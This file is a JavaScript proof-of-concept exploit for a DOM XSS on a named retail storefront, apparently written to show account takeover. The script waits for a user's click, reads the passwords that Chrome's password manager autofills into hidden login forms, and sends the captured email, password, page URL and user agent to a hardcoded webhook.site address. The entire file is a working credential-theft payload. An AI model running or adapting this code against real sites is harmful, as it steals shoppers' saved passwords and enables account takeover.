/*
 * theory.com DOM XSS -> account takeover PoC
 *
 * Gadget: the storefront renders a hidden login modal form and side login form
 * in the DOM of product pages (#login-form-email-loginModal /
 * #login-form-password-loginModal, #side-login-form-email-sideLoginForm /
 * #side-login-form-password-sideLoginForm). After the first trusted user click
 * on the page, Chrome's password manager autofills the shopper's saved email
 * and password into those hidden fields. This script (loaded by the XSS)
 * reads the autofilled password and sends the credentials to the attacker.
 *
 * The same read also works against the profile page current-password field
 * (#password / dwfrm_profile_login_oldpassword).
 */
(function () {
  'use strict';

  var EXFIL_URL = 'https://webhook.site/2684544c-1f0d-4817-b5df-cfda16a03ea9';

  if (window.__theoryPocLoaded) return;
  window.__theoryPocLoaded = true;

  var sent = Object.create(null);
  var emailSelectors = [
    '#login-form-email-loginModal',
    '#side-login-form-email-sideLoginForm',
    '#email'
  ];
  var passwordSelectors = [
    '#login-form-password-loginModal',
    '#side-login-form-password-sideLoginForm',
    '#password'
  ];

  function pick(selectors) {
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value) return String(el.value);
    }
    return '';
  }

  function send(email, password, phase) {
    if (!password) return;
    var key = email + '\n' + password;
    if (sent[key]) return;
    sent[key] = true;

    var data = {
      phase: phase,
      email: email,
      password: password,
      page: location.href,
      ua: navigator.userAgent,
      ts: new Date().toISOString()
    };
    window.__theoryPocResult = data;

    try {
      var body = JSON.stringify(data);
      var queued = false;
      if (navigator.sendBeacon) {
        queued = navigator.sendBeacon(EXFIL_URL, body);
      }
      if (!queued) {
        var img = new Image();
        img.src = EXFIL_URL + '/?d=' + encodeURIComponent(body);
      }
    } catch (e) {}
  }

  function scan(phase) {
    var email = pick(emailSelectors);
    var password = pick(passwordSelectors);
    if (password) send(email, password, phase);
  }

  function arm() {
    // A trusted click anywhere on the page makes Chrome autofill the saved
    // credentials into the hidden login forms. Poll briefly after the gesture
    // to catch the fill, then keep a slow poll for late fills.
    var events = ['click', 'pointerdown', 'mousedown', 'focusin', 'keydown', 'touchstart'];
    var armed = false;

    function onGesture(e) {
      if (!e.isTrusted) return;
      armed = true;
      scan('gesture-immediate');
      var n = 0;
      var t = setInterval(function () {
        scan('post-gesture');
        if (++n >= 20) clearInterval(t); // 20 x 200ms = 4s
      }, 200);
    }

    events.forEach(function (ev) {
      document.addEventListener(ev, onGesture, true);
    });

    scan('load');
    setInterval(function () {
      scan(armed ? 'poll-armed' : 'poll');
    }, 1000);
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', arm);
  } else {
    arm();
  }
})();
